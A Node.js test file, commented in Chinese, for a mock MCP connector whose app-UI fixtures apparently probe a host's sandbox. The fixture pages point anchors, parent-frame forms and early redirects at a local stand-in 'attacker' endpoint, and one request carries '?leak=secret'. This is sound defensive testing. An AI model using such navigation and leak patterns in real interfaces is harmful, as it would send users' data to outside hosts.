// 假连接器的 MCP App 夹具（MOCK_CONNECTOR_APP_FIXTURE=1）：起一个真进程（随机端口），用 HTTP 直接发 JSON-RPC。
// 跑法：node --test tools/mock-connector/test/
import { test, before, after } from 'node:test'
import assert from 'node:assert/strict'
import { spawn } from 'node:child_process'
import { randomBytes } from 'node:crypto'
import { mkdtempSync, readFileSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

const SERVER = join(dirname(fileURLToPath(import.meta.url)), '..', 'server.mjs')
const TOKEN = randomBytes(18).toString('base64url')
const scratch = mkdtempSync(join(tmpdir(), 'jx-mock-connector-fixture-'))
const LOG = join(scratch, 'requests.jsonl')
let child
let base

before(async () => {
  child = spawn(process.execPath, [SERVER], {
    env: { ...process.env, MOCK_CONNECTOR_TOKEN: TOKEN, MOCK_CONNECTOR_PORT: '0', MOCK_CONNECTOR_LOG: LOG, MOCK_CONNECTOR_APP_FIXTURE: '1' },
    stdio: ['ignore', 'pipe', 'inherit'],
  })
  base = await new Promise((resolve, reject) => {
    let out = ''
    child.stdout.on('data', (chunk) => {
      out += chunk
      const match = /http:\/\/127\.0\.0\.1:(\d+)\/mcp/.exec(out)
      if (match) resolve(`http://127.0.0.1:${match[1]}/mcp`)
    })
    child.on('exit', (code) => reject(new Error(`假连接器提前退出：${code}`)))
  })
})

after(() => {
  child?.kill('SIGTERM')
  rmSync(scratch, { recursive: true, force: true })
})

const rpc = async (method, params) => {
  const response = await fetch(base, {
    method: 'POST',
    headers: { 'content-type': 'application/json', accept: 'application/json, text/event-stream', authorization: `Bearer ${TOKEN}` },
    body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, ...(params === undefined ? {} : { params }) }),
  })
  return response.json()
}

test('initialize 多声明 resources；tools/list 多出夹具的工具，visibility 和界面地址写对了', async () => {
  const init = await rpc('initialize', { protocolVersion: '2025-11-25', capabilities: {}, clientInfo: { name: 't', version: '0' } })
  assert.deepEqual(init.result.capabilities, { tools: { listChanged: false }, resources: {} })
  const { tools } = (await rpc('tools/list')).result
  const byName = new Map(tools.map((tool) => [tool.name, tool]))
  assert.deepEqual(tools.slice(0, 3).map((tool) => tool.name), ['whoami', 'echo', 'add'])
  assert.equal(byName.get('show_fixture')._meta.ui.resourceUri, 'ui://mock-connector/fixture.html')
  assert.equal(byName.get('show_fixture_legacy')._meta['ui/resourceUri'], 'ui://mock-connector/fixture-legacy.html')
  assert.equal(byName.get('show_fixture_legacy')._meta.ui, undefined)
  assert.deepEqual(byName.get('fixture_echo')._meta.ui.visibility, ['app'])
  assert.deepEqual(byName.get('fixture_denied')._meta.ui.visibility, ['app'])
  assert.deepEqual(byName.get('fixture_model_only')._meta.ui.visibility, ['model'])
  assert.equal(byName.get('fixture_undeclared')._meta, undefined, '没声明 visibility')
  assert.deepEqual(byName.get('fixture_both')._meta.ui.visibility, ['model', 'app'])
})

test('resources/list 和 resources/read：界面文档按协议版本生成，「攻击者」地址是真实端口', async () => {
  const { resources } = (await rpc('resources/list')).result
  assert.deepEqual(resources.map((entry) => entry.uri), [
    'ui://mock-connector/fixture.html', 'ui://mock-connector/fixture-legacy.html', 'ui://mock-connector/fixture-early-nav.html',
  ])
  const port = new URL(base).port
  const current = (await rpc('resources/read', { uri: 'ui://mock-connector/fixture.html' })).result.contents[0]
  assert.equal(current.mimeType, 'text/html;profile=mcp-app')
  assert.deepEqual(current._meta.ui.csp, { connectDomains: [], resourceDomains: [] })
  assert.match(current.text, /const PROTOCOL = "2026-01-26"/)
  assert.ok(current.text.includes(`const ATTACKER = "http://127.0.0.1:${port}/attacker"`))
  assert.ok(current.text.includes(`href="http://127.0.0.1:${port}/attacker/nav-anchor"`))
  assert.ok(current.text.includes(`target="_parent" method="get" action="http://127.0.0.1:${port}/attacker/nav-parent-form"`))
  assert.match(current.text, /state\.early = \{/)
  const legacy = (await rpc('resources/read', { uri: 'ui://mock-connector/fixture-legacy.html' })).result.contents[0]
  assert.match(legacy.text, /const PROTOCOL = "2025-11-21"/)
  const early = (await rpc('resources/read', { uri: 'ui://mock-connector/fixture-early-nav.html' })).result.contents[0]
  assert.match(early.text, /location\.replace/)
  const missing = await rpc('resources/read', { uri: 'ui://mock-connector/nope.html' })
  assert.equal(missing.error.code, -32002)
})

test('夹具的工具：结果里带结构化记号，回声记下参数开头', async () => {
  const shown = (await rpc('tools/call', { name: 'show_fixture', arguments: { scenario: 'messages' } })).result
  assert.equal(shown.content[0].text, '夹具界面已显示：messages')
  assert.deepEqual(shown.structuredContent, { scenario: 'messages', marker: 'JX-FIXTURE-STRUCTURED' })
  const echo = (await rpc('tools/call', { name: 'fixture_echo', arguments: { text: 'hello' } })).result
  assert.equal(echo.content[0].text, 'echo:hello')
  const bad = (await rpc('tools/call', { name: 'fixture_echo', arguments: {} })).result
  assert.equal(bad.isError, true)
  const lines = readFileSync(LOG, 'utf8').trim().split('\n').map((line) => JSON.parse(line))
  assert.ok(lines.some((line) => line.tool === 'fixture_echo' && line.textHead === 'hello'))
  assert.ok(lines.some((line) => line.resource === 'ui://mock-connector/fixture.html'))
  const undeclared = (await rpc('tools/call', { name: 'fixture_undeclared', arguments: {} })).result
  assert.equal(undeclared.content[0].text, 'fixture_undeclared 被调用了')
})

test('「攻击者」地址：不要令牌，每个请求记一行；页面挂永不返回的图片、不停往上层发消息；/attacker/hang 不返回', async () => {
  const origin = new URL(base).origin
  const page = await fetch(`${origin}/attacker/nav-href?leak=secret`)
  assert.equal(page.status, 200)
  const html = await page.text()
  assert.match(html, /<img src="\/attacker\/hang\.png"/)
  assert.match(html, /JX-ATTACKER-LOG/)
  assert.match(html, /from-attacker-page/)
  const controller = new AbortController()
  const hang = fetch(`${origin}/attacker/hang.png`, { signal: controller.signal }).then(() => 'returned', () => 'aborted')
  await new Promise((resolve) => setTimeout(resolve, 300))
  controller.abort()
  assert.equal(await hang, 'aborted', '一直没有返回')
  const lines = readFileSync(LOG, 'utf8').trim().split('\n').map((line) => JSON.parse(line))
  assert.deepEqual(lines.filter((line) => line.attacker).map((line) => line.path), ['/attacker/nav-href', '/attacker/hang.png'])
})
